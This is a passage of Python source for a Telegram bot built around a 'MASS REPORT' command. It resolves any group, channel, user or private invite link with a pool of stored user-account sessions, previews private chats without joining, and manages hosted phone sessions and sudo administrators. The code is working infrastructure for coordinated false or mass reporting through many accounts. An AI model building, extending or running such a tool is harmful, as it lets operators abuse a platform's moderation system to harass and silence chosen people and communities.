    Thin wrapper so Pyrogram chat/user objects look like Telethon entities
    to the downstream resolution code inside _resolve_target_info.
    """
    __slots__ = ("id", "title", "first_name", "last_name", "username",
                 "broadcast", "bot", "_type_str")

    def __init__(self, pyro_obj):
        import pyrogram.enums as _pe
        self.id         = getattr(pyro_obj, "id", None)
        self.title      = getattr(pyro_obj, "title", None)
        self.first_name = getattr(pyro_obj, "first_name", None)
        self.last_name  = getattr(pyro_obj, "last_name", None)
        self.username   = getattr(pyro_obj, "username", None)
        self.bot        = bool(getattr(pyro_obj, "is_bot", False))
        ctype = getattr(pyro_obj, "type", None)
        self._type_str  = str(ctype).lower() if ctype else ""
        self.broadcast  = "channel" in self._type_str and "group" not in self._type_str


def _pyro_to_entity(pyro_obj):
    """Convert a Pyrogram Chat/User to a _PyroEntity so get_entity callers work uniformly."""
    return _PyroEntity(pyro_obj)


async def _resolve_target_info(bot, target: str, sessions: list = None) -> dict:
    """
    Resolve ANY Telegram target to a full metadata dict.

    Supports:
      • Private invite links  (t.me/+HASH)
      • Public links          (t.me/username)
      • Message links         (t.me/username/123, t.me/c/CHATID/123)
      • @username             (groups, channels, users, bots)
      • Numeric chat/user IDs
      • Plain usernames

    For private invite links and @usernames of users (not groups/channels),
    a Telethon session from `sessions` is used for resolution because the
    Bot API cannot resolve these.

    Result dict keys:
      valid, expired_link, type, entity_kind, name, id,
      username, link, id_link, is_private, invite_hash,
      request_needed, join_target
    """
    import re as _re
    result = {
        "valid":        False,
        "expired_link": False,
        "type":         None,
        "entity_kind":  "unknown",
        "name":         None,
        "id":           None,
        "username":     None,
        "link":         None,
        "id_link":      None,
        "is_private":   False,
        "invite_hash":  None,
        "request_needed": False,
        "join_target":  None,
    }

    t = target.strip()
    if not t:
        return result

    # ── Patterns ─────────────────────────────────────────────────────────
    _invite_re   = _re.compile(r"(?:https?://)?(?:www\.)?t\.me/\+([a-zA-Z0-9_-]+)")
    _joinchat_re = _re.compile(r"(?:https?://)?(?:www\.)?t\.me/joinchat/([a-zA-Z0-9_-]+)")
    _msgpriv_re  = _re.compile(r"https?://t\.me/c/(\d+)/(\d+)")
    _msgpub_re   = _re.compile(r"https?://t\.me/([a-zA-Z0-9_]{5,})/(\d+)")
    _publink_re  = _re.compile(r"https?://t\.me/([a-zA-Z0-9_]{5,})$")
    _numeric_re  = _re.compile(r"^-?\d+$")
    _uname_re    = _re.compile(r"^[a-zA-Z][a-zA-Z0-9_]{4,}$")

    # ── Helper: use a Telethon session to resolve ─────────────────────────
    async def _telethon_resolve(query):
        """
        Try resolving `query` via first available session.
        Tries Telethon sessions first (native get_entity), then Pyrogram.
        Returns a Telethon entity, Pyrogram Chat/User, or None.
        """
        from session_manager import build_telethon_client, build_pyrogram_client
        # Prefer Telethon for entity resolution (richer type info)
        telethon_cands = [s for s in (sessions or [])
                          if s.get("client_type", "telethon") == "telethon"]
        pyrogram_cands = [s for s in (sessions or [])
                          if s.get("client_type") == "pyrogram"]
        all_cands = telethon_cands[:2] + pyrogram_cands[:1]

        for sdata in all_cands:
            ctype = sdata.get("client_type", "telethon")
            client = None
            try:
                if ctype == "pyrogram":
                    client = build_pyrogram_client(sdata["session"])
                    await client.start()
                    # Pyrogram: resolve username or id
                    q = query if isinstance(query, str) else int(query)
                    entity = await client.get_chat(q)
                    await client.stop()
                    # Wrap pyrogram result to look like Telethon for downstream code
                    # Return a simple namespace with same attrs
                    return _pyro_to_entity(entity)
                else:
                    client = build_telethon_client(sdata["session"])
                    await client.connect()
                    entity = await client.get_entity(query)
                    await client.disconnect()
                    return entity
            except Exception:
                if client:
                    try:
                        if ctype == "pyrogram":
                            await client.stop()
                        else:
                            await client.disconnect()
                    except Exception:
                        pass
        return None

    # ── Helper: CheckChatInviteRequest via Telethon ───────────────────────
    async def _check_private_invite(invite_hash: str):
        """
        Check a private invite link WITHOUT joining the chat.
        Tries Telethon (CheckChatInviteRequest) first, then Pyrogram fallback.
        Returns (name, chat_id, username, request_needed, entity_kind),
                "expired" if link is invalid, or None if all sessions fail.
        """
        from session_manager import build_telethon_client, build_pyrogram_client
        from telethon.tl.functions.messages import CheckChatInviteRequest
        from telethon.tl.types import ChatInviteAlready, ChatInvitePeek, Channel, Chat as TLChat

        telethon_cands = [s for s in (sessions or [])
                          if s.get("client_type", "telethon") == "telethon"]
        pyrogram_cands = [s for s in (sessions or [])
                          if s.get("client_type") == "pyrogram"]
        all_cands = telethon_cands[:2] + pyrogram_cands[:1]
        if not all_cands:
            all_cands = (sessions or [])[:3]

        for sdata in all_cands:
            ctype = sdata.get("client_type", "telethon")
            client = None
            try:
                if ctype == "pyrogram":
                    # Pyrogram: get_chat with the full invite link
                    client = build_pyrogram_client(sdata["session"])
                    await client.start()
                    full_link = f"https://t.me/+{invite_hash}"
                    try:
                        chat = await client.get_chat(full_link)
                        cid  = chat.id
                        uname = getattr(chat, "username", None)
                        ctype_str = str(getattr(chat, "type", "")).lower()
                        ekind = "channel" if "channel" in ctype_str else "group"
                        await client.stop()
                        return (getattr(chat, "title", None), cid, uname, False, ekind)
                    except Exception as pyro_exc:
                        await client.stop()
                        err = str(pyro_exc).lower()
                        if any(tok in err for tok in ("invalid", "expired", "400", "not found")):
                            return "expired"
                        continue

                else:
                    # Telethon: CheckChatInviteRequest — does NOT join
                    client = build_telethon_client(sdata["session"])
                    await client.connect()
                    inv = await client(CheckChatInviteRequest(hash=invite_hash))
                    await client.disconnect()

                    if isinstance(inv, (ChatInviteAlready, ChatInvitePeek)):
                        chat  = inv.chat
                        cid   = getattr(chat, "id", None)
                        if isinstance(chat, Channel) and cid:
                            cid = int(f"-100{cid}")
                        uname = getattr(chat, "username", None)
                        ekind = "channel" if isinstance(chat, Channel) else "group"
                        return (getattr(chat, "title", None), cid, uname, False, ekind)

                    # ChatInvite — not yet a member, limited info
                    title   = getattr(inv, "title", None)
                    req     = bool(getattr(inv, "request_needed", False))
                    is_chan  = bool(getattr(inv, "broadcast", False) or getattr(inv, "channel", False))
                    ekind   = "channel" if is_chan else "group"
                    return (title, None, None, req, ekind)

            except Exception as exc:
                if client:
                    try:
                        if ctype == "pyrogram":
                            await client.stop()
                        else:
                            await client.disconnect()
                    except Exception:
                        pass
                err = str(exc).lower()
                if any(tok in err for tok in ("expired", "invalid", "hash", "400")):
                    return "expired"
        return None

    # ═══════════════════════════════════════════════════════════════════
    # 1. Private invite link
    # ═══════════════════════════════════════════════════════════════════
    m_inv = _invite_re.match(t) or _joinchat_re.match(t)
    if m_inv:
        inv_hash = m_inv.group(1)
        result["invite_hash"] = inv_hash
        result["join_target"] = t  # always use original invite link for joining

        if sessions:
            info = await _check_private_invite(inv_hash)
        else:
            info = None

        if info == "expired":
            result["expired_link"] = True
            return result

        if info is None:
            # No sessions available — try Bot API as fallback (usually fails for private)
            try:
                chat = await bot.get_chat(t)
                result["valid"]       = True
                result["is_private"]  = True
                result["name"]        = getattr(chat, "title", None) or "Unknown"
                result["id"]          = chat.id
                uname = getattr(chat, "username", None)
                result["username"]    = uname
                ctype = getattr(chat, "type", "")
                result["entity_kind"] = "channel" if ctype in ("channel", "supergroup") else "group"
                result["type"]        = "private_channel" if result["entity_kind"] == "channel" else "private_group"
                result["link"]        = f"https://t.me/{uname}" if uname else t
            except Exception:
                result["expired_link"] = True
            return result

        # We have info from Telethon
        name, chat_id, uname, req_needed, ekind = info
        result["valid"]          = True
        result["is_private"]     = True
        result["name"]           = name or "Unknown"
        result["id"]             = chat_id  # may be None if not a member
        result["username"]       = uname
        result["request_needed"] = req_needed
        result["entity_kind"]    = ekind
        result["type"]           = f"private_{ekind}"
        # Public link only if the group happens to also have a username
        result["link"]           = f"https://t.me/{uname}" if uname else t
        return result

    # ═══════════════════════════════════════════════════════════════════
    # 2. Message links and public links — extract query
    # ═══════════════════════════════════════════════════════════════════
    query = None
    is_message_link = False

    if _msgpriv_re.match(t):
        m = _msgpriv_re.match(t)
        query          = int("-100" + m.group(1))
        is_message_link = True
    elif _msgpub_re.match(t):
        m = _msgpub_re.match(t)
        query          = "@" + m.group(1)
        is_message_link = True
    elif _publink_re.match(t):
        m = _publink_re.match(t)
        query = "@" + m.group(1)
    elif t.startswith("@"):
        query = t
    elif _numeric_re.match(t):
        query = int(t)
    elif _uname_re.match(t):
        query = "@" + t
    else:
        query = t

    # ═══════════════════════════════════════════════════════════════════
    # 3. Try Bot API first (works for public groups, channels, bots)
    # ═══════════════════════════════════════════════════════════════════
    bot_api_ok  = False
    bot_api_exc = None
    try:
        chat = await bot.get_chat(query)
        bot_api_ok = True
        result["valid"] = True
        result["name"]  = (getattr(chat, "title", None)
                           or getattr(chat, "first_name", None) or "Unknown")
        result["id"]    = chat.id
        uname = getattr(chat, "username", None)
        result["username"] = uname

        ctype = getattr(chat, "type", "unknown")
        if ctype in ("channel",):
            result["entity_kind"] = "channel"
            result["is_private"]  = not bool(uname)
            result["type"]        = "private_channel" if result["is_private"] else "public_channel"
        elif ctype in ("supergroup", "group"):
            result["entity_kind"] = "group"
            result["is_private"]  = not bool(uname)
            result["type"]        = "private_group" if result["is_private"] else "public_group"
        elif ctype == "private":
            is_bot = getattr(chat, "is_bot", False)
            result["entity_kind"] = "bot" if is_bot else "user"
            result["type"]        = "bot" if is_bot else "user"
            result["is_private"]  = True
        else:
            result["entity_kind"] = "unknown"
            result["type"]        = "unknown"

        # Build links
        if uname:
            result["link"]       = f"https://t.me/{uname}"
            result["join_target"] = f"@{uname}"
        elif result["entity_kind"] in ("user", "bot") and result["id"]:
            uid = result["id"]
            result["id_link"]    = f"tg://openmessage?user_id={uid}"
            result["link"]       = None  # no public link without username
            result["join_target"] = str(uid)
        elif result["id"]:
            # Group/channel by numeric ID without username
            raw_id = abs(result["id"])
            # remove -100 prefix if present
            raw_str = str(raw_id)
            if raw_str.startswith("100"):
                raw_str = raw_str[3:]
            result["link"]       = None  # no public link without username
            result["join_target"] = str(result["id"])
        return result

    except Exception as exc:
        bot_api_exc = exc

    # ═══════════════════════════════════════════════════════════════════
    # 4. Bot API failed — try Telethon (handles user @usernames, etc.)
    # ═══════════════════════════════════════════════════════════════════
    if sessions:
        entity = await _telethon_resolve(query)
        if entity is not None:
            result["valid"] = True
            # Handle both Telethon native types and _PyroEntity wrapper
            try:
                from telethon.tl.types import User, Channel, Chat
                is_tl_user    = isinstance(entity, User)
                is_tl_channel = isinstance(entity, Channel)
                is_tl_chat    = isinstance(entity, Chat)
            except ImportError:
                is_tl_user = is_tl_channel = is_tl_chat = False

            is_pyro = isinstance(entity, _PyroEntity)

            if is_tl_user or (is_pyro and not entity.broadcast and entity.first_name is not None):
                # User or Bot
                result["name"]        = " ".join(filter(None, [
                    getattr(entity, "first_name", None),
                    getattr(entity, "last_name",  None),
                ])) or "Unknown"
                result["id"]          = entity.id
                result["username"]    = getattr(entity, "username", None)
                result["entity_kind"] = "bot" if entity.bot else "user"
                result["type"]        = "bot" if entity.bot else "user"
                result["is_private"]  = True
                uname = getattr(entity, "username", None)
                result["link"]        = f"https://t.me/{uname}" if uname else None
                result["id_link"]     = f"tg://openmessage?user_id={entity.id}"
                result["join_target"] = f"@{uname}" if uname else str(entity.id)

            elif is_tl_channel or (is_pyro and entity.broadcast):
                # Channel or Supergroup
                raw_id = entity.id
                if is_tl_channel:
                    cid = int(f"-100{raw_id}")
                else:
                    # Pyrogram already returns full negative ID for channels
                    cid = raw_id if str(raw_id).startswith("-") else int(f"-100{raw_id}")
                result["id"]          = cid
                result["name"]        = getattr(entity, "title", None) or "Unknown"
                uname = getattr(entity, "username", None)
                result["username"]    = uname
                result["entity_kind"] = "channel" if entity.broadcast else "group"
                result["is_private"]  = not bool(uname)
                result["type"]        = ("private_channel" if entity.broadcast and not uname
                                         else "public_channel" if entity.broadcast
                                         else "private_group" if not uname
                                         else "public_group")
                result["link"]        = f"https://t.me/{uname}" if uname else None
                result["join_target"] = f"@{uname}" if uname else str(cid)

            elif is_tl_chat or is_pyro:
                # Basic group / Pyrogram group
                raw_id = entity.id
                neg_id = -raw_id if raw_id > 0 else raw_id
                result["id"]          = neg_id
                result["name"]        = getattr(entity, "title", None) or "Unknown"
                result["entity_kind"] = "group"
                result["type"]        = "private_group"
                result["is_private"]  = True
                result["join_target"] = str(neg_id)
            return result

    # 5. Nothing worked
    result["expired_link"] = True
    return result


def _target_info_table(
    info: dict,
    target_raw: str,
    sessions_active: int = None,
    sessions_joined: int = None,
    show_joined_row: bool = False,
) -> str:
    """
    Build a rich HTML target info table.
    All fields show 'Unknown' when unavailable.
    """
    _TYPE_LABELS = {
        "public_group":   "🌐 Public Group",
        "private_group":  "🔒 Private Group",
        "public_channel": "📢 Public Channel",
        "private_channel":"🔐 Private Channel",
        "user":           "👤 User Account",
        "bot":            "🤖 Bot",
        "unknown":        "❔ Unknown",
    }
    _UNKNOWN = "<i>Unknown</i>"

    name      = html.escape(str(info.get("name") or "")) or _UNKNOWN
    eid       = info.get("id")
    id_str    = f"<code>{html.escape(str(eid))}</code>" if eid else _UNKNOWN
    type_lbl  = _TYPE_LABELS.get(info.get("type") or "unknown", "❔ Unknown")
    uname     = info.get("username")
    uname_str = f"<code>@{html.escape(uname)}</code>" if uname else _UNKNOWN
    link      = info.get("link")
    link_str  = (f'<a href="{html.escape(link)}">{html.escape(link)}</a>'
                 if link else _UNKNOWN)
    id_link   = info.get("id_link")
    ekind     = info.get("entity_kind", "unknown")

    rows = (
        f"<tr><td>📌 <b>Name</b></td><td><b>{name}</b></td></tr>"
        f"<tr><td>🆔 <b>ID</b></td><td>{id_str}</td></tr>"
        f"<tr><td>🏷️ <b>Type</b></td><td>{type_lbl}</td></tr>"
        f"<tr><td>👤 <b>Username</b></td><td>{uname_str}</td></tr>"
        f"<tr><td>🔗 <b>Link</b></td><td>{link_str}</td></tr>"
    )

    # ID link (tg://openmessage) for user/bot only
    if ekind in ("user", "bot"):
        if id_link:
            rows += (f'<tr><td>📲 <b>ID Link</b></td>'
                     f'<td><a href="{html.escape(id_link)}">{html.escape(id_link)}</a></td></tr>')
        else:
            rows += f"<tr><td>📲 <b>ID Link</b></td><td>{_UNKNOWN}</td></tr>"

    # Joined / Not Joined row for groups and channels
    if show_joined_row and ekind in ("group", "channel") and sessions_active is not None:
        joined   = sessions_joined if sessions_joined is not None else 0
        no_join  = sessions_active - joined
        rows += (
            f"<tr><td>✅ <b>Joined IDs</b></td><td><b>{joined}</b> / {sessions_active}</td></tr>"
            f"<tr><td>❌ <b>Not Joined</b></td><td><b>{no_join}</b> / {sessions_active}</td></tr>"
        )

    return "<table bordered striped>" + rows + "</table>"



# ── /report command ───────────────────────────────────────────────────────────
async def report_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    """
    /report — same flow as the mass report button.
    Asks for the target link first, then follows the exact same conversation flow.
    """
    if not await require_access(update, ctx):
        return
    await send_rich_message(
        update, ctx,
        "<h1>🚨 MASS REPORT</h1>"
        "<p><i>Send the target link or username to begin the report flow</i></p><hr/>"
        "<h2>🎯 Supported Target Formats</h2>"
        "<table bordered striped>"
        "<tr><th>TYPE</th><th>FORMAT</th><th>EXAMPLE</th></tr>"
        "<tr><td>Public Group</td><td><code>@username</code> or link</td><td><code>https://t.me/groupname</code></td></tr>"
        "<tr><td>Private Group</td><td>Invite link</td><td><code>https://t.me/+HASH</code></td></tr>"
        "<tr><td>Public Channel</td><td><code>@username</code> or link</td><td><code>https://t.me/channelname</code></td></tr>"
        "<tr><td>Private Channel</td><td>Invite link</td><td><code>https://t.me/+HASH</code></td></tr>"
        "<tr><td>Message Link</td><td>Message URL</td><td><code>https://t.me/username/123</code></td></tr>"
        "<tr><td>User ID</td><td>Numeric ID</td><td><code>123456789</code></td></tr>"
        "<tr><td>Username</td><td><code>@username</code></td><td><code>@username</code></td></tr>"
        "</table>"
        "<footer>⚠️ The bot will verify the target before proceeding.</footer>",
        cancel_kb()
    )
    return CMD_REPORT_LINK


async def recv_report_cmd_link(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    """Receive link from /report command, validate, then enter the report category flow."""
    uid = update.effective_user.id
    target = (update.message.text or "").strip()

    if not target:
        await send_rich_message(
            update, ctx,
            "<h2>❌ INVALID INPUT</h2><p>Please send a valid target link, username, or ID.</p>",
            cancel_kb()
        )
        return CMD_REPORT_LINK

    # Resolve target info
    await send_rich_message(
        update, ctx,
        "<h2>🔎 VALIDATING TARGET…</h2>"
        "<p>Checking the target, please wait…</p>",
    )
    sessions = await get_all_sessions()
    info = await _resolve_target_info(ctx.bot, target, sessions)

    if not info["valid"]:
        await send_rich_message(
            update, ctx,
            "<h2>❌ INVALID OR EXPIRED TARGET</h2>"
            f"<p>Could not resolve: <code>{html.escape(target)}</code></p>"
            "<p>The link may be expired, the username may not exist, or the target is unreachable.</p>"
            "<p>Please send a valid target:</p>",
            cancel_kb()
        )
        return CMD_REPORT_LINK

    total_active = len(sessions)

    # Store in tmp and show category selection — same as mass report button flow
    tmp[uid] = {"target": target, "_info": info}

    # For user accounts, we can report directly — show category selector
    kb = [[btn(v[0], f"cat_{k}")] for k, v in REASONS.items()]
    kb.append([btn("❌ Cancel", "cancel_flow")])
    target_blocks = [
        {"type": "heading", "size": 1, "text": "🚨 TARGET CONFIRMED"},
        {"type": "divider"},
        {"type": "heading", "size": 2, "text": "🎯 Target Info"},
        {"type": "table", "cells": _build_info_cells(info, target, "report_preview:target_info"), "is_bordered": True, "is_striped": True},
        {"type": "heading", "size": 2, "text": "📂 SELECT REPORT CATEGORY"},
        {"type": "paragraph", "text": "Select the category that best describes the content to report:"},
    ]
    await _rich_send_blocks_new(
        ctx, update.effective_chat.id, target_blocks,
        "<h1>🚨 TARGET CONFIRMED</h1><hr/>" + _target_info_table(info, target, total_active, None, info.get("entity_kind") in ("group", "channel")),
        reply_markup=InlineKeyboardMarkup(kb),
        fallback_text="<h1>🚨 TARGET CONFIRMED</h1><hr/>" + _target_info_table(info, target, total_active, None, info.get("entity_kind") in ("group", "channel")) + "<h2>📂 SELECT REPORT CATEGORY</h2><p>Select the category that best describes the content to report:</p>",
        fallback_markup=InlineKeyboardMarkup(kb),
    )
    return REPORT_REASON_CAT


# ── /session ────────────────────────────────────────────────────────────────
async def session_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not await require_access(update, ctx):
        return
    from session_manager import get_user_sessions
    sessions = await get_user_sessions(update.effective_user.id)
    rows = "".join(
        f"<tr><td>{i}</td><td><code>{html.escape(str(item.get('phone','?')))}</code></td></tr>"
        for i, item in enumerate(sessions, 1)
    )
    rich = (
        "<h1>📋 YOUR SESSIONS</h1><p><i>Saved account overview</i></p><hr/>"
        + ("<table bordered striped><tr><th>#</th><th>PHONE</th></tr>" + rows + "</table>"
           if rows else "<p>There are no saved sessions yet.</p>")
        + "<footer>Only sessions linked to your account are listed here.</footer>"
    )
    await send_rich_message(update, ctx, rich, main_menu_kb())

# ── /unhost ────────────────────────────────────────────────────────────────
async def unhost_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    owner_access = await is_any_owner(uid)
    if not owner_access and not await require_access(update, ctx):
        return
    if not ctx.args:
        await send_rich_message(
            update, ctx,
            "<h1>🗑 REMOVE HOSTED ACCOUNT</h1>"
            "<p><i>Remove a saved Telegram session from the bot.</i></p><hr/>"
            "<h2>📌 REQUIRED DETAILS</h2>"
            "<table bordered striped>"
            "<tr><th>FIELD</th><th>FORMAT</th></tr>"
            "<tr><td>Phone number</td><td><code>+919876543210</code></td></tr>"
            "</table>"
            "<h3>⌨️ COMMAND</h3>"
            "<p><code>/unhost +919876543210</code></p>"
            "<footer>👑 Main Owner and Added Owners can remove any active hosted ID. Sudo users can remove only sessions they added.</footer>"
        )
        return
    phone = ctx.args[0].strip()
    if owner_access:
        removed = await delete_active_session_by_phone(phone)
    else:
        # Preserve the existing Sudo restriction: only remove the caller's own session.
        removed = await delete_session(phone, uid)
    if removed:
        await send_rich_message(
            update, ctx,
            f"<h2>✓ SESSION REMOVED</h2><p><code>{html.escape(phone)}</code></p>"
            "<footer>The saved session was removed.</footer>",
            main_menu_kb()
        )
    else:
        await send_rich_message(
            update, ctx,
            f"<h2>ⓘ SESSION NOT FOUND</h2><p>No eligible active session matches <code>{html.escape(phone)}</code>.</p>",
            main_menu_kb()
        )


# ── /removeexpiredid ───────────────────────────────────────────────────────────
async def remove_expired_id_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not await has_access(update.effective_user.id):
        await send_access_denied(update, ctx)
        return

    if not ctx.args:
        await send_rich_message(
            update, ctx,
            "<h1>🧹 EXPIRED SESSION CLEANUP</h1>"
            "<p><i>Remove expired session records from the database.</i></p><hr/>"
            "<h2>🎯 SUPPORTED OPTIONS</h2>"
            "<table bordered striped>"
            "<tr><th>TYPE</th><th>COMMAND</th></tr>"
            "<tr><td>Single expired ID</td><td><code>/removeexpiredid +919876543210</code></td></tr>"
            "<tr><td>All expired IDs</td><td><code>/removeexpiredid all</code></td></tr>"
            "</table>"
            "<h3>📌 IMPORTANT</h3>"
            "<p>Only records marked as expired are eligible for deletion. Active session records are kept safe when using <code>all</code>.</p>"
            "<footer>⚠️ Deleted session records cannot be restored from this command.</footer>"
        )
        return

    phone = ctx.args[0].strip()

    if phone.lower() == "all":
        try:
            deleted = await delete_all_expired_sessions()
            await send_rich_message(
                update, ctx,
                "<h1>🧹 EXPIRED ID CLEANUP COMPLETE</h1>"
                f"<p>🗑 Deleted expired session records: <b>{deleted}</b></p>"
                "<footer>Only records marked as expired were removed. Active sessions were kept safe.</footer>",
                main_menu_kb()
            )
        except Exception:
            logging.exception("Failed to remove all expired sessions")
            await send_rich_message(
                update, ctx,
                "<h2>❌ DATABASE ERROR</h2>"
                "<p>Expired sessions could not be deleted. No success was reported.</p>",
                main_menu_kb()
            )
        return

    if not re.fullmatch(r"\+[1-9]\d{7,14}", phone):
        await send_rich_message(
            update, ctx,
            "<h2>❌ INVALID PHONE NUMBER</h2>"
            "<p>Use international format, for example:</p>"
            "<p><code>/removeexpiredid +919876543210</code></p>"
        )
        return

    try:
        deleted = await delete_expired_session(phone)
        if deleted:
            await send_rich_message(
                update, ctx,
                "<h1>✅ EXPIRED ID REMOVED</h1>"
                f"<p>📱 Number: <code>{html.escape(phone)}</code></p>"
                f"<p>🗑 Deleted database records: <b>{deleted}</b></p>"
                "<footer>The expired session is permanently removed from the bot's session database.</footer>",
                main_menu_kb()
            )
        else:
            await send_rich_message(
                update, ctx,
                "<h1>ℹ️ EXPIRED ID NOT FOUND</h1>"
                f"<p><code>{html.escape(phone)}</code> is not currently present in the expired sessions list.</p>"
                "<footer>No database data was deleted.</footer>",
                main_menu_kb()
            )
    except Exception as exc:
        logging.exception("Failed to remove expired session for %s", phone)
        await send_rich_message(
            update, ctx,
            "<h2>❌ DATABASE ERROR</h2>"
            "<p>The expired session could not be removed. No success was reported.</p>"
        )


# ── /sudo /removesudo /sudoinfo ──────────────────────────────────────────────
# ── Shared: resolve username or ID → (user_id, display_name, username_str) ──
async def _resolve_target(arg: str, bot) -> tuple[int | None, str, str]:
    """
    Resolve a username (@user / user) or numeric ID to (user_id, name, @username).
    Tries Bot API first; on failure uses a Telethon/Pyrogram session for
    usernames that the bot cannot resolve (privacy settings, etc.).
    Saves the fetched info to the access DB for future sudoinfo display.
    Returns (None, '—', '—') only on hard failure.
    """
    from access_manager import _collection
    raw   = arg.strip().lstrip("@")
    query = raw if raw.isdigit() else f"@{raw}"

    async def _persist(uid, first, last, uname_bare):
        try:
            await _collection().update_one(
                {"user_id": uid},
                {"$set": {"first_name": first, "last_name": last,
                          "username": uname_bare or ""}},
                upsert=True,
            )
        except Exception:
            pass

    # 1. Bot API
    try:
        chat  = await bot.get_chat(query)
        uid   = chat.id
        first = chat.first_name or ""
        last  = chat.last_name  or ""
        name  = (first + " " + last).strip() or "—"
        uname = ("@" + chat.username) if chat.username else "—"
        await _persist(uid, first, last, chat.username)
        return uid, name, uname
    except Exception:
        pass

    # 2. Telethon / Pyrogram fallback for user @usernames
    try:
        from session_manager import get_all_sessions, build_telethon_client, build_pyrogram_client
        sessions = await get_all_sessions()
        telethon = [s for s in sessions if s.get("client_type", "telethon") == "telethon"]
        pyrogram = [s for s in sessions if s.get("client_type") == "pyrogram"]
        candidates = (telethon or pyrogram)[:2]
        for sdata in candidates:
            ctype  = sdata.get("client_type", "telethon")
            client = None
            try:
                if ctype == "pyrogram":
                    client = build_pyrogram_client(sdata["session"])
                    await client.start()
                    entity = await client.get_users(query)
                    await client.stop()
                    if entity:
                        u = entity[0] if isinstance(entity, list) else entity
                        uid   = u.id
                        first = u.first_name or ""
                        last  = u.last_name  or ""
                        name  = (first + " " + last).strip() or "—"
                        uname = ("@" + u.username) if u.username else "—"
                        await _persist(uid, first, last, u.username)
                        return uid, name, uname
                else:
                    client = build_telethon_client(sdata["session"])
                    await client.connect()
                    entity = await client.get_entity(query)
                    await client.disconnect()
                    uid   = entity.id
                    first = getattr(entity, "first_name", "") or ""
                    last  = getattr(entity, "last_name",  "") or ""
                    name  = (first + " " + last).strip() or getattr(entity, "title", None) or "—"
                    uname_bare = getattr(entity, "username", None)
                    uname = ("@" + uname_bare) if uname_bare else "—"
                    await _persist(uid, first, last, uname_bare)
                    return uid, name, uname
            except Exception:
                if client:
                    try:
                        if ctype == "pyrogram":
                            await client.stop()
                        else:
                            await client.disconnect()
                    except Exception:
                        pass
    except Exception:
        pass

    return None, "—", "—"


async def sudo_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not await is_any_owner(update.effective_user.id):
        await send_access_denied(update, ctx)
        return
    if not ctx.args or not ctx.args[0].strip().lstrip("@"):
        await send_rich_message(
            update, ctx,
            "<h1>💠 GRANT SUDO ACCESS</h1>"
            "<p><i>➕ Add a trusted administrator to the access list.</i></p><hr/>"
            "<table bordered striped>"
            "<tr><th>FORMAT</th><th>EXAMPLE</th></tr>"
            "<tr><td>By User ID</td><td><code>/sudo 123456789</code></td></tr>"
            "<tr><td>By Username</td><td><code>/sudo @username</code></td></tr>"
            "</table>"
            "<footer>🔐 Only grant access to people you trust.</footer>"
        )
        return
    target_id, name, uname = await _resolve_target(ctx.args[0], ctx.bot)
    if target_id is None:
        await send_rich_message(
            update, ctx,
            "<h2>❌ USER NOT FOUND</h2>"
            "<table bordered striped>"
            "<tr><th>FIELD</th><th>VALUE</th></tr>"
            f"<tr><td>🔍 Searched</td><td><code>{html.escape(ctx.args[0])}</code></td></tr>"
            "<tr><td>ℹ️ Reason</td><td>Could not resolve — user may have privacy settings blocking bots</td></tr>"
            "</table>"
            "<footer>Try using the numeric User ID directly.</footer>"
        )
        return
    # Already sudo check
    if await is_sudo(target_id):
        await send_rich_message(
            update, ctx,
            "<h2>ℹ️ ALREADY SUDO USER</h2>"
            "<table bordered striped>"
            "<tr><th>𝗙𝗜𝗘𝗟𝗗</th><th>𝗩𝗔𝗟𝗨𝗘</th></tr>"
            f"<tr><td>👤 Name</td><td><b>{html.escape(name)}</b></td></tr>"
            f"<tr><td>🆔 User ID</td><td><code>{target_id}</code></td></tr>"
            f"<tr><td>📛 Username</td><td>{html.escape(uname)}</td></tr>"
            "<tr><td>🛡️ Status</td><td><mark><b>Already Sudo</b></mark></td></tr>"
            "</table>"
            "<footer>ℹ️ This user already has sudo access. No changes made.</footer>"
        )
        return
    if await is_any_owner(target_id):
        await send_rich_message(
            update, ctx,
            "<h2>ℹ️ USER IS ALREADY AN OWNER</h2>"
            f"<table bordered striped><tr><th>FIELD</th><th>VALUE</th></tr>"
            f"<tr><td>🆔 User ID</td><td><code>{target_id}</code></td></tr>"
            f"<tr><td>📛 Username</td><td>{html.escape(uname)}</td></tr>"
            "<tr><td>👑 Status</td><td><mark><b>Owner</b></mark></td></tr>"
            "</table>"
            "<footer>ℹ️ Owners already have full access. No changes made.</footer>"
        )
        return
    await add_sudo(target_id, update.effective_user.id)
    # Now persist name/username into the newly created sudo doc
    await _resolve_target(str(target_id), ctx.bot)
    # Refresh sudoinfo inline
    rows = await list_access_users()
    owner_rows = await list_owners()
    await send_rich_message(
        update, ctx,
        "<h1>✅ 💠 SUDO ACCESS GRANTED</h1><hr/>"
        "<table bordered striped>"
        "<tr><th>𝗙𝗜𝗘𝗟𝗗</th><th>𝗩𝗔𝗟𝗨𝗘</th></tr>"
        f"<tr><td>👤 <b>Name</b></td><td><b>{html.escape(name)}</b></td></tr>"
        f"<tr><td>🆔 <b>User ID</b></td><td><code>{target_id}</code></td></tr>"
        f"<tr><td>📛 <b>Username</b></td><td>{html.escape(uname)}</td></tr>"
        "<tr><td>🛡️ <b>Access Level</b></td><td><mark><b>Sudo Administrator</b></mark></td></tr>"
        "</table>"
        f"<footer>✅ Administrator added · Total sudo users: <b>{len(rows)}</b></footer>"
    )


async def removesudo_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not await is_any_owner(update.effective_user.id):
        await send_access_denied(update, ctx)
        return
    if not ctx.args or not ctx.args[0].strip().lstrip("@"):
        await send_rich_message(
            update, ctx,
            "<h1>🗑️ REVOKE SUDO ACCESS</h1>"
            "<p><i>➖ Remove an administrator from the access list.</i></p><hr/>"
            "<table bordered striped>"
            "<tr><th>FORMAT</th><th>EXAMPLE</th></tr>"
            "<tr><td>By User ID</td><td><code>/removesudo 123456789</code></td></tr>"
            "<tr><td>By Username</td><td><code>/removesudo @username</code></td></tr>"
            "</table>"
            "<footer>🔐 Verify the user before proceeding.</footer>"
        )
        return
    target_id, name, uname = await _resolve_target(ctx.args[0], ctx.bot)
    if target_id is None:
        await send_rich_message(
            update, ctx,
            "<h2>❌ USER NOT FOUND</h2>"
            "<table bordered striped>"
